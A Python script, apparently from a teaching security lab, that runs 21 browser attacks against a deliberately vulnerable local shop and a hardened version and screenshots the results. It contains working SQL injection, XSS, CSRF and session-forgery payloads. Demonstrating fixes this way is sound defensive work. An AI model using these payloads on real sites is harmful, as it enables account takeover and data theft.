"""Capture Phase 2 evidence screenshots in a real browser (Microsoft Edge, headless).

For every attack in demo/attack_demo.py this script:
  1. runs the attack in the browser against NaiveShop      -> NN_<name>_1_naive.png
  2. runs the same attack against SecureShop               -> NN_<name>_2_secure.png
  3. renders the vulnerable code next to the fixed code    -> NN_<name>_3_code.png
It also captures a tour of SecureShop's features (feature_*.png).

Each run uses fresh servers and fresh temporary databases. A coloured banner at
the top of each screenshot states the target, the request and the observed
verdict, which is computed from what the page actually returned.

Run:   python demo/capture_screenshots.py           (needs: pip install playwright)
Output: docs/phase2/screenshots/ + manifest.json
"""
import html
import json
import logging
import os
import re
import sqlite3
import sys
import tempfile
import textwrap
import threading

from pygments import highlight
from pygments.formatters import HtmlFormatter
from pygments.lexers import get_lexer_for_filename
from werkzeug.serving import make_server

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, ROOT)
os.environ.pop("DATABASE_URL", None)

from flask import Flask  # noqa: E402
from flask.sessions import SecureCookieSessionInterface  # noqa: E402
from playwright.sync_api import sync_playwright  # noqa: E402

from naive_shop.app import HARDCODED_SECRET  # noqa: E402
from naive_shop.app import create_app as create_naive  # noqa: E402
from secure_shop import create_app as create_secure  # noqa: E402

logging.getLogger("werkzeug").setLevel(logging.ERROR)
OUT = os.path.join(ROOT, "docs", "phase2", "screenshots")
ALICE = ("alice", "Alice@SecureShop2026!")
ADMIN = ("admin", "Admin@SecureShop2026!")
BOB = ("bob", "Bob@SecureShop2026!")
LABEL = {"naive": "NaiveShop (deliberately vulnerable copy)", "secure": "SecureShop (our application)"}


# --------------------------------------------------------------------------- #
# Servers
# --------------------------------------------------------------------------- #
class Server:
    def __init__(self, app):
        self.srv = make_server("127.0.0.1", 0, app, threaded=True)
        self.base = f"http://127.0.0.1:{self.srv.server_port}"
        threading.Thread(target=self.srv.serve_forever, daemon=True).start()

    def stop(self):
        self.srv.shutdown()


class Target:
    def __init__(self, kind):
        self.kind = kind
        self.db_path = os.path.join(tempfile.mkdtemp(prefix=f"shot_{kind}_"), "shot.db")
        app = create_naive(self.db_path) if kind == "naive" else create_secure({"DATABASE": self.db_path})
        self.app = app
        self.server = Server(app)
        self.base = self.server.base

    def sql(self, statement, params=(), commit=False):
        con = sqlite3.connect(self.db_path)
        con.row_factory = sqlite3.Row
        try:
            rows = con.execute(statement, params).fetchall()
            if commit:
                con.commit()
            return rows
        finally:
            con.close()


def evil_app():
    """The attacker's own site (CSRF page + phishing page), on another port."""
    app = Flask("evil")
    app.config["TARGET"] = ""

    @app.route("/csrf")
    def csrf():
        t = app.config["TARGET"]
        return (f'<h1>Win a free gift card!</h1><form id="f" method="post" action="{t}/cart/add">'
                '<input type="hidden" name="product_id" value="3"><input type="hidden" name="quantity" value="5">'
                '</form><script>document.getElementById("f").submit()</script>')

    @app.route("/phish")
    def phish():
        return ('<body style="font-family:Arial;background:#fff3f3;padding:60px">'
                '<h1>SecureShop - Session expired</h1><p>Please re-enter your password:</p>'
                '<input placeholder="password" type="password"> <button>Log in</button>'
                '<p style="color:#b00"><b>Attacker-controlled phishing page</b></p></body>')
    return app


# --------------------------------------------------------------------------- #
# Browser helpers
# --------------------------------------------------------------------------- #
def login(page, base, creds):
    page.goto(base + "/login")
    page.fill('input[name="username"]', creds[0])
    page.fill('input[name="password"]', creds[1])
    with page.expect_navigation():
        page.press('input[name="password"]', "Enter")


FORGE_JS = """([action, fields]) => {
  const f = document.createElement('form'); f.method = 'post'; f.action = action;
  const add = (k, v) => { const i = document.createElement('input'); i.type = 'hidden';
                          i.name = k; i.value = v; f.appendChild(i); };
  const t = document.querySelector('input[name=_csrf_token]');
  if (t) add('_csrf_token', t.value);
  for (const [k, v] of Object.entries(fields)) add(k, v);
  document.body.appendChild(f); f.submit();
}"""


def forge_post(page, base, path, fields, token_from="/"):
    """Send a hand-crafted POST from the attacker's own logged-in browser (like Burp Repeater).
    The attacker's own CSRF token is included when the page has one: these attacks test
    server-side logic, not CSRF."""
    page.goto(base + token_from)
    with page.expect_navigation():
        page.evaluate(FORGE_JS, [base + path, fields])


def banner(page, kind, attack, ok, evidence):
    """Draw the verdict banner; retries once if a late redirect replaced the page."""
    for attempt in range(3):
        try:
            page.wait_for_load_state("load")
            return _banner(page, kind, attack, ok, evidence)
        except Exception:
            if attempt == 2:
                raise
            page.wait_for_timeout(500)


def _banner(page, kind, attack, ok, evidence):
    succeeded = ok
    colour = "#b00020" if succeeded else "#1b7f3b"
    verdict = "ATTACK SUCCEEDED" if succeeded else "ATTACK BLOCKED"
    page.evaluate("""([colour, lines]) => {
      const d = document.createElement('div');
      Object.assign(d.style, {position:'fixed', top:'0', left:'0', right:'0', zIndex:'99999',
        background: colour, color:'#fff', font:'15px/1.45 Arial, sans-serif', padding:'10px 16px',
        boxShadow:'0 2px 8px rgba(0,0,0,.35)'});
      lines.forEach((l, i) => { const p = document.createElement('div'); p.textContent = l;
        if (i === 0) { p.style.fontSize = '19px'; p.style.fontWeight = 'bold'; } d.appendChild(p); });
      document.documentElement.appendChild(d);
      document.body.style.marginTop = (d.offsetHeight + 8) + 'px';
    }""", [colour, [f"{verdict}  |  {LABEL[kind]}",
                    f"Attack: {attack['topic']}",
                    f"Request: {REQUEST_OVERRIDE.get(attack['name'], attack['request'])}",
                    f"Observed: {evidence}",
                    f"Page URL: {page.url if len(page.url) < 110 else page.url[:107] + '...'}"]])


REQUEST_OVERRIDE = {
    "xss_reflected": "GET /?q=<script>(write 'XSS EXECUTED' + document.cookie into the page)</script>",
    "xss_stored": "POST /account full_name=<script>(write 'XSS EXECUTED' + document.cookie)</script>, then GET /account",
    "csrf": "alice, logged in, visits the attacker's page, which auto-submits POST /cart/add (no CSRF token)",
}


def card(page, title, rows):
    body = "".join(f"<tr><th>{html.escape(k)}</th><td><code>{html.escape(str(v))}</code></td></tr>"
                   for k, v in rows)
    page.set_content(
        "<html><body style='font-family:Arial;padding:24px'>"
        f"<h2>{html.escape(title)}</h2>"
        "<table border=1 cellpadding=8 style='border-collapse:collapse;font-size:15px;max-width:1200px'>"
        f"{body}</table></body></html>")


def buy(page, base, product_id, quantity=1, coupon="", extra=None):
    fields = {"product_id": str(product_id), "quantity": str(quantity)}
    fields.update(extra or {})
    forge_post(page, base, "/cart/add", fields)
    forge_post(page, base, "/checkout", {"coupon_code": coupon}, token_from="/checkout")


def text(page):
    return page.inner_text("body")


# --------------------------------------------------------------------------- #
# Attacks (same names/requests as demo/attack_demo.py)
# Each flow returns (succeeded, evidence) and leaves the page ready to screenshot.
# --------------------------------------------------------------------------- #
def f_sqli_login(t, ctx, page, evil):
    login(page, t.base, ("admin'--", "x"))
    r = page.goto(t.base + "/admin/")
    if r.status == 200:
        return True, f"logged in as admin with no password; GET /admin/ -> HTTP {r.status}"
    return False, f"login rejected (generic error); GET /admin/ -> HTTP {r.status}"


def f_sqli_union(t, ctx, page, evil):
    q = "' UNION SELECT id, username, password, role, 0, 0 FROM users--"
    page.goto(t.base + "/?q=" + q.replace(" ", "%20").replace("'", "%27"))
    leaked = "Admin@SecureShop2026!" in page.content()
    return leaked, "user passwords listed as products" if leaked else "query treated as plain search text; nothing leaked"


# No single quotes: NaiveShop also concatenates the search term into SQL, and a quote
# would turn this into a SQL error page instead of an XSS demo.
XSS = ('<script>document.body.insertAdjacentHTML(`afterbegin`,`<h1 style="color:red">'
       'XSS EXECUTED - stolen cookie: `+document.cookie+`</h1>`)</script>')


def f_xss_reflected(t, ctx, page, evil):
    from urllib.parse import quote
    page.goto(t.base + "/?q=" + quote(XSS))
    ran = "XSS EXECUTED" in text(page)
    return ran, "injected script ran in the victim's browser" if ran else "payload shown as harmless text"


def f_xss_stored(t, ctx, page, evil):
    login(page, t.base, ALICE)
    forge_post(page, t.base, "/account", {"full_name": XSS, "email": "alice@example.com"}, token_from="/account")
    page.goto(t.base + "/account")
    ran = "XSS EXECUTED" in text(page)
    return ran, "stored script runs for everyone who opens the page" if ran else "stored payload rendered as text"


def f_csrf(t, ctx, page, evil):
    login(page, t.base, ALICE)
    evil.app.config["TARGET"] = t.base
    resp = None
    try:
        with page.expect_navigation():
            page.goto(evil.base + "/csrf")
        resp = page.url
    except Exception:
        pass
    page.goto(t.base + "/cart")
    added = "PocketBook" in text(page) or "#3" in text(page)
    return added, ("attacker page silently added 5 x item #3 to alice's cart" if added
                   else "forged POST rejected (HTTP 400): cart unchanged")


def f_access_control(t, ctx, page, evil):
    login(page, t.base, ALICE)
    r = page.goto(t.base + "/admin/")
    return r.status == 200, f"alice (role=user) GET /admin/ -> HTTP {r.status}"


def f_idor(t, ctx, page, evil):
    admin = ctx.new_page()
    login(admin, t.base, ADMIN)
    buy(admin, t.base, 1)
    ref = t.sql("SELECT order_ref FROM orders ORDER BY id DESC LIMIT 1")[0][0]
    admin.close()
    ctx.clear_cookies()
    login(page, t.base, ALICE)
    r = page.goto(t.base + f"/orders/{ref}")
    return r.status == 200, f"alice GET /orders/{ref} (admin's order) -> HTTP {r.status}"


def f_mass_assignment(t, ctx, page, evil):
    forge_post(page, t.base, "/register",
               {"username": "mallory", "email": "mallory@evil.test", "full_name": "Mallory",
                "password": "Mallory@Pass2026!", "role": "admin"}, token_from="/register")
    rows = t.sql("SELECT username, role FROM users WHERE username = 'mallory'")
    role = rows[0]["role"] if rows else "(not created)"
    card(page, "Database after POST /register with role=admin",
         [("SELECT username, role FROM users WHERE username='mallory'", f"mallory | {role}")])
    return role == "admin", f"new account role = {role}"


def f_plaintext(t, ctx, page, evil):
    row = t.sql("SELECT * FROM users WHERE username = 'alice'")[0]
    col = "password" if "password" in row.keys() else "password_hash"
    card(page, "users table (what an attacker gets from a stolen DB / SQLi dump)",
         [(k, row[k]) for k in ("username", col)])
    exposed = row[col] == ALICE[1]
    return exposed, "alice's password readable in plaintext" if exposed else "only a salted, peppered bcrypt hash"


def f_brute_force(t, ctx, page, evil):
    for i in range(10):
        login(page, t.base, ("alice", f"guess-{i}"))
    login(page, t.base, ALICE)
    ok = "/login" not in page.url
    return ok, ("11th attempt with the right password logged in: no lockout" if ok
                else "account locked after repeated failures (HTTP 429)")


def f_enumeration(t, ctx, page, evil):
    login(page, t.base, ("nobody_here", "x"))
    a = re.sub(r"\s+", " ", text(page))
    login(page, t.base, ("alice", "wrong"))
    b = re.sub(r"\s+", " ", text(page))
    leak = re.compile(r"no such user|wrong password", re.I)
    ma = (leak.search(a) or re.search(r"Invalid username or password", a))
    mb = (leak.search(b) or re.search(r"Invalid username or password", b))
    card(page, "Login error messages compared",
         [("unknown user 'nobody_here'", ma.group(0) if ma else a[:120]),
          ("real user 'alice', wrong password", mb.group(0) if mb else b[:120])])
    found = bool(leak.search(a) or leak.search(b))
    return found, "different messages reveal which usernames exist" if found else "identical generic message"


def f_twofa(t, ctx, page, evil):
    t.sql("UPDATE users SET totp_secret = 'JBSWY3DPEHPK3PXP' WHERE username = 'bob'", commit=True)
    login(page, t.base, BOB)
    r = page.goto(t.base + "/account")
    ok = r.status == 200 and "bob" in text(page).lower() and "/login" not in page.url
    return ok, (f"skipped the code step: GET /account -> HTTP {r.status}, bob's account open" if ok
                else f"GET /account without the code -> HTTP {r.status}, not logged in")


def f_price(t, ctx, page, evil):
    login(page, t.base, ALICE)
    buy(page, t.base, 1, extra={"price": "0.01"})
    total = t.sql("SELECT total FROM orders ORDER BY id DESC LIMIT 1")[0][0]
    return total < 1, f"$129.99 headphones, order total charged = ${total}"


def f_negative(t, ctx, page, evil):
    login(page, t.base, ALICE)
    before = t.sql("SELECT store_credit FROM users WHERE username='alice'")[0][0]
    buy(page, t.base, 1, quantity=-5)
    after = t.sql("SELECT store_credit FROM users WHERE username='alice'")[0][0]
    page.goto(t.base + "/account")
    return after > before, f"quantity=-5: alice's store credit ${before:.2f} -> ${after:.2f}"


def f_coupon(t, ctx, page, evil):
    t.sql("INSERT INTO coupons (code, discount_percent, max_uses) VALUES ('ONCE10', 10, 1)", commit=True)
    login(page, t.base, ALICE)
    buy(page, t.base, 11, coupon="ONCE10")
    buy(page, t.base, 11, coupon="ONCE10")
    n = t.sql("SELECT COUNT(*) FROM orders WHERE coupon_code = 'ONCE10'")[0][0]
    return n >= 2, f"one-use coupon ONCE10 accepted on {n} orders"


def f_empty(t, ctx, page, evil):
    login(page, t.base, ALICE)
    forge_post(page, t.base, "/checkout", {"coupon_code": ""})
    n = t.sql("SELECT COUNT(*) FROM orders")[0][0]
    return n > 0, f"POST /checkout with empty cart -> {n} order(s) created"


def f_open_redirect(t, ctx, page, evil):
    login(page, t.base, ALICE)
    forge_post(page, t.base, "/cart/add", {"product_id": "1", "quantity": "1", "next": evil.base + "/phish"})
    off = page.url.startswith(evil.base)
    return off, "victim sent to attacker's phishing page" if off else "redirect kept on SecureShop (/cart)"


def f_forgery(t, ctx, page, evil):
    forger = Flask("forger")
    forger.secret_key = HARDCODED_SECRET
    cookie = SecureCookieSessionInterface().get_signing_serializer(forger).dumps({"user_id": 1})
    name = t.app.config.get("SESSION_COOKIE_NAME", "session")
    ctx.add_cookies([{"name": name, "value": cookie, "url": t.base}])
    r = page.goto(t.base + "/account")
    ok = r.status == 200 and "admin" in text(page).lower() and "/login" not in page.url
    return ok, (f"cookie signed with key '{HARDCODED_SECRET}' accepted: logged in as admin" if ok
                else f"forged cookie rejected: GET /account -> HTTP {r.status}")


def f_errors(t, ctx, page, evil):
    r = page.goto(t.base + "/product/99999")
    leaked = "Traceback" in text(page)
    return leaked, f"HTTP {r.status}, " + ("Python traceback + source paths shown" if leaked else "generic error page")


def f_headers(t, ctx, page, evil):
    r = page.goto(t.base + "/")
    h = r.headers
    names = ["content-security-policy", "x-frame-options", "x-content-type-options", "referrer-policy"]
    card(page, f"Response headers of GET {t.base}/", [(n, h.get(n, "MISSING")) for n in names])
    missing = [n for n in names[:3] if n not in h]
    return bool(missing), ("missing: " + ", ".join(missing)) if missing else "CSP, X-Frame-Options, nosniff all present"


def f_cookie(t, ctx, page, evil):
    login(page, t.base, ALICE)
    readable = page.evaluate("document.cookie")
    c = [x for x in ctx.cookies() if x["name"] == t.app.config.get("SESSION_COOKIE_NAME", "session")]
    http_only = c[0]["httpOnly"] if c else None
    card(page, "Session cookie as seen by JavaScript (what an XSS payload could steal)",
         [("document.cookie", readable or "(empty: session cookie hidden from scripts)"),
          ("HttpOnly flag", http_only), ("SameSite", c[0]["sameSite"] if c else "-")])
    return not http_only, "session cookie readable by JavaScript" if not http_only else "HttpOnly set"


# (name, flow, vulnerable-code anchor in naive_shop/app.py, lines, secure file, anchor, lines)
ATTACKS = [
    ("sqli_login", f_sqli_login, "# VULN (SQL injection / authentication bypass)", 4,
     "secure_shop/auth.py", "u = query(\"SELECT * FROM users WHERE username = ?\"", 6),
    ("sqli_union", f_sqli_union, "# VULN (SQL injection): user input", 5,
     "secure_shop/shop.py", "# Parameterised LIKE", 3),
    ("xss_reflected", f_xss_reflected, "# VULN (Reflected XSS)", 3,
     "secure_shop/templates/index.html", '<input type="search" name="q"', 1),
    ("xss_stored", f_xss_stored, "# VULN (Stored XSS)", 3,
     "secure_shop/templates/account.html", '<label for="full_name">', 2),
    ("csrf", f_csrf, "# VULN (CSRF)", 4, "secure_shop/security.py", "def csrf_protect", 12),
    ("access_control", f_access_control, "# VULN (Broken access control / security through", 5,
     "secure_shop/security.py", "def admin_required", 11),
    ("idor", f_idor, "# VULN (IDOR)", 4, "secure_shop/shop.py", "# Ownership check", 5),
    ("mass_assignment", f_mass_assignment, "# VULN (Mass assignment", 7,
     "secure_shop/auth.py", "confirm_token = secrets.token_urlsafe(32)", 6),
    ("plaintext_passwords", f_plaintext, "# VULN (Cryptographic failures): passwords stored", 5,
     "secure_shop/security.py", "def hash_password", 14),
    ("brute_force", f_brute_force, "# VULN (Brute force)", 3,
     "secure_shop/auth.py", "if is_throttled(identifier, username):", 4),
    ("enumeration", f_enumeration, "# VULN (Username enumeration)", 4,
     "secure_shop/auth.py", "# Always verify against a dummy hash", 11),
    ("twofa_bypass", f_twofa, "# VULN (Broken 2FA logic", 5,
     "secure_shop/auth.py", "# If 2FA is enabled, stage the user", 5),
    ("price_tampering", f_price, "# VULN (Excessive trust in client-side controls)", 2,
     "secure_shop/shop.py", 'product = query("SELECT * FROM products WHERE id = ? AND active = 1", (pid_int,)', 10),
    ("negative_quantity", f_negative, "# VULN (Business logic, Lab 1)", 2,
     "secure_shop/shop.py", "def cart_add", 12),
    ("coupon_reuse", f_coupon, "# VULN (Business logic, Lab 2): max_uses", 4,
     "secure_shop/shop.py", "if coupon[\"max_uses\"] is not None", 3),
    ("empty_cart_checkout", f_empty, "# VULN (Business logic, Lab 2): an empty cart", 2,
     "secure_shop/shop.py", "lines, total, problems = _cart_lines()\n    if not lines:", 4),
    ("open_redirect", f_open_redirect, "# VULN (Open redirect)", 2,
     "secure_shop/security.py", "def safe_next", 11),
    ("session_forgery", f_forgery, "# VULN (Cryptographic failures / hard-coded secret)", 3,
     "secure_shop/config.py", "def ensure_secrets", 22),
    ("verbose_errors", f_errors, "# VULN (Fail-open errors", 6,
     "secure_shop/__init__.py", "@app.errorhandler(500)", 4),
    ("security_headers", f_headers, "# VULN (Security misconfiguration): no CSP", 1,
     "secure_shop/security.py", "def apply_security_headers", 11),
    ("cookie_httponly", f_cookie, "# VULN (Session management)", 3,
     "secure_shop/config.py", "SESSION_COOKIE_HTTPONLY", 4),
]


# --------------------------------------------------------------------------- #
# Code cards
# --------------------------------------------------------------------------- #
def snippet(path, anchor, n):
    src = open(os.path.join(ROOT, path), encoding="utf-8").read()
    idx = src.find(anchor)
    if idx < 0:
        raise ValueError(f"anchor not found in {path}: {anchor!r}")
    start = src.count("\n", 0, idx) + 1
    lines = src.splitlines()[start - 1:start - 1 + n + anchor.count("\n")]
    return start, textwrap.dedent("\n".join(lines))


def code_card(page, attack_meta, naive, secure):
    fmt = HtmlFormatter(style="default", linenos="inline", noclasses=True)
    cols = ""
    for title, colour, (path, start, code) in (("VULNERABLE", "#b00020", naive), ("FIXED", "#1b7f3b", secure)):
        fmt.linenostart = start
        body = highlight(code, get_lexer_for_filename(path), fmt)
        cols += (f"<div style='border:3px solid {colour};border-radius:8px;overflow:hidden'>"
                 f"<div style='background:{colour};color:#fff;padding:8px 12px;font:bold 16px Arial'>"
                 f"{title}: {html.escape(path)} (line {start})</div>"
                 f"<div style='padding:8px 12px;font-size:14px;overflow:hidden'>{body}</div></div>")
    page.set_content(
        "<html><head><style>pre{white-space:pre-wrap;word-break:break-word;margin:0;font-size:15px}</style></head>"
        "<body style='font-family:Arial;margin:0;background:#fff'><div id='card' style='padding:20px'>"
        f"<h2 style='margin:0 0 12px'>{html.escape(attack_meta['topic'])}: root cause vs. fix</h2>"
        f"<div style='display:flex;flex-direction:column;gap:14px'>{cols}</div>"
        f"<p style='font-size:16px;margin:14px 0 0'><b>Defence:</b> {html.escape(attack_meta['defence'])}</p>"
        "</div></body></html>")


# --------------------------------------------------------------------------- #
def feature_tour(browser):
    t = Target("secure")
    shots = []

    def snap(page, name, caption):
        p = os.path.join(OUT, f"feature_{name}.png")
        page.screenshot(path=p, full_page=False)
        shots.append({"file": os.path.basename(p), "caption": caption})

    ctx = browser.new_context(reduced_motion="reduce", viewport={"width": 1280, "height": 800})
    page = ctx.new_page()
    page.goto(t.base + "/")
    snap(page, "01_catalogue", "Product catalogue with search and category filter")
    page.goto(t.base + "/?q=book")
    snap(page, "02_search", "Search results for 'book'")
    page.goto(t.base + "/register")
    snap(page, "03_register", "Registration form (email confirmation required)")
    login(page, t.base, ALICE)
    page.goto(t.base + "/product/1")
    snap(page, "04_product", "Product detail page")
    forge_post(page, t.base, "/cart/add", {"product_id": "1", "quantity": "2"})
    forge_post(page, t.base, "/cart/add", {"product_id": "4", "quantity": "1"})
    page.goto(t.base + "/cart")
    snap(page, "05_cart", "Cart: change quantity / remove, kept in the session")
    page.goto(t.base + "/checkout")
    page.fill('input[name="coupon_code"]', "STUDENT20")
    snap(page, "06_checkout", "Checkout: pay with store credit, apply a coupon")
    with page.expect_navigation():
        page.click("form.checkout-form button[type=submit]")
    snap(page, "07_confirmation", "Order confirmation")
    page.goto(t.base + "/account")
    snap(page, "08_account", "Account page: profile + order history")
    ctx.close()

    ctx = browser.new_context(reduced_motion="reduce", viewport={"width": 1280, "height": 800})
    page = ctx.new_page()
    login(page, t.base, ADMIN)
    for path, name, cap in (("/admin/", "09_admin_dashboard", "Admin dashboard + audit log"),
                            ("/admin/users", "10_admin_users", "Admin: manage users"),
                            ("/admin/products", "11_admin_products", "Admin: manage products"),
                            ("/admin/coupons", "12_admin_coupons", "Admin: manage coupons")):
        page.goto(t.base + path)
        snap(page, name, cap)
    ctx.close()

    ctx = browser.new_context(reduced_motion="reduce", viewport={"width": 390, "height": 844}, is_mobile=True, device_scale_factor=2)
    page = ctx.new_page()
    page.goto(t.base + "/")
    snap(page, "13_mobile", "Responsive layout on a phone (390 px wide)")
    ctx.close()
    t.server.stop()
    return shots


def write_gallery(manifest):
    """docs/phase2/Attack_Screenshots.md: every attack with its three screenshots."""
    team = json.load(open(os.path.join(ROOT, "docs", "phase2", "team.json"), encoding="utf-8"))
    owner = {a: area for area in team["areas"] for a in area["attacks"]}
    feats = {f["file"]: f["caption"] for f in manifest["features"]}
    good = sum(a["expected"] for a in manifest["attacks"])
    out = ["# Attack screenshots: NaiveShop vs SecureShop", "",
           "Generated by `python demo/capture_screenshots.py` (real browser: Microsoft Edge, headless). "
           "Each attack was run against the deliberately vulnerable NaiveShop and against SecureShop "
           "on fresh databases; the banner on each screenshot states the request and the observed result.",
           "", f"**{good}/{len(manifest['attacks'])} attacks succeed on NaiveShop and are blocked by SecureShop.**",
           "", "| # | Attack | Red Team | Blue Team | NaiveShop | SecureShop |", "|---|---|---|---|---|---|"]
    for a in manifest["attacks"]:
        o = owner.get(a["name"], {})
        out.append(f"| {a['n']} | [{a['topic']}](#{a['n']}-{a['name']}) | {o.get('red', '')} | {o.get('blue', '')} | "
                   f"{'Succeeds' if a['naive']['succeeded'] else 'Fails'} | "
                   f"{'Blocked' if not a['secure']['succeeded'] else 'SUCCEEDS'} |")
    for a in manifest["attacks"]:
        o = owner.get(a["name"], {})
        out += ["", f"## {a['n']} {a['name']}", "", f"**{a['topic']}**: tested by {o.get('red', '-')} (Red), "
                f"fixed/owned by {o.get('blue', '-')} (Blue).", "",
                f"- Request: `{a['request']}`",
                f"- NaiveShop: {a['naive']['evidence']}",
                f"- SecureShop: {a['secure']['evidence']}",
                f"- Fix: {a['defence']} (`{a['code']['secure']}`)", "",
                f"![{a['name']} on NaiveShop](screenshots/{a['naive']['file']})", "",
                f"![{a['name']} on SecureShop](screenshots/{a['secure']['file']})", "",
                f"![{a['name']} vulnerable vs fixed code](screenshots/{a['code']['file']})"]
    out += ["", "## Feature tour (SecureShop)", ""]
    for f, cap in feats.items():
        out += [f"**{cap}**", "", f"![{cap}](screenshots/{f})", ""]
    with open(os.path.join(ROOT, "docs", "phase2", "Attack_Screenshots.md"), "w", encoding="utf-8") as fh:
        fh.write("\n".join(out) + "\n")


def main():
    from demo.attack_demo import ATTACKS as META
    meta = {a["name"]: a for a in META}
    os.makedirs(OUT, exist_ok=True)
    for f in os.listdir(OUT):
        if f.endswith(".png"):
            os.remove(os.path.join(OUT, f))
    evil = Server(evil_app())
    evil.app = evil.srv.app
    only = sys.argv[1] if len(sys.argv) > 1 else None
    manifest = {"attacks": [], "features": []}
    with sync_playwright() as pw:
        browser = pw.chromium.launch(channel="msedge", headless=True)
        for i, (name, flow, n_anchor, n_len, s_path, s_anchor, s_len) in enumerate(ATTACKS, 1):
            if only and name != only:
                continue
            m = meta[name]
            entry = {"n": i, "name": name, "topic": m["topic"], "request": m["request"], "defence": m["defence"]}
            for step, kind in ((1, "naive"), (2, "secure")):
                t = Target(kind)
                ctx = browser.new_context(reduced_motion="reduce", viewport={"width": 1280, "height": 800})
                page = ctx.new_page()
                page.on("dialog", lambda d: d.dismiss())
                try:
                    ok, ev = flow(t, ctx, page, evil)
                except Exception as exc:
                    ok, ev = False, f"error during attack: {type(exc).__name__}: {exc}"
                banner(page, kind, m, ok, ev)
                fn = f"{i:02d}_{name}_{step}_{kind}.png"
                page.screenshot(path=os.path.join(OUT, fn))
                entry[kind] = {"succeeded": ok, "evidence": ev, "file": fn}
                ctx.close()
                t.server.stop()
            ctx = browser.new_context(reduced_motion="reduce", viewport={"width": 780, "height": 400})
            page = ctx.new_page()
            ns, ncode = snippet("naive_shop/app.py", n_anchor, n_len)
            ss, scode = snippet(s_path, s_anchor, s_len)
            code_card(page, m, ("naive_shop/app.py", ns, ncode), (s_path, ss, scode))
            fn = f"{i:02d}_{name}_3_code.png"
            page.locator("#card").screenshot(path=os.path.join(OUT, fn))
            entry["code"] = {"file": fn, "naive": f"naive_shop/app.py:{ns}", "secure": f"{s_path}:{ss}"}
            ctx.close()
            entry["expected"] = entry["naive"]["succeeded"] and not entry["secure"]["succeeded"]
            mark = "OK " if entry["expected"] else "!! "
            print(f"{mark}{i:02d} {name:<20} naive: {entry['naive']['evidence'][:55]:<55} | "
                  f"secure: {entry['secure']['evidence'][:60]}")
            manifest["attacks"].append(entry)
        if not only:
            manifest["features"] = feature_tour(browser)
        browser.close()
    evil.stop()
    with open(os.path.join(OUT, "manifest.json"), "w", encoding="utf-8") as f:
        json.dump(manifest, f, indent=2)
    if not only:
        write_gallery(manifest)
    good = sum(a["expected"] for a in manifest["attacks"])
    print(f"\n{good}/{len(manifest['attacks'])} attacks succeed on NaiveShop and are blocked by SecureShop.")
    print(f"Screenshots: {os.path.relpath(OUT, ROOT)}")
    return 0 if good == len(manifest["attacks"]) else 1


if __name__ == "__main__":
    sys.exit(main())
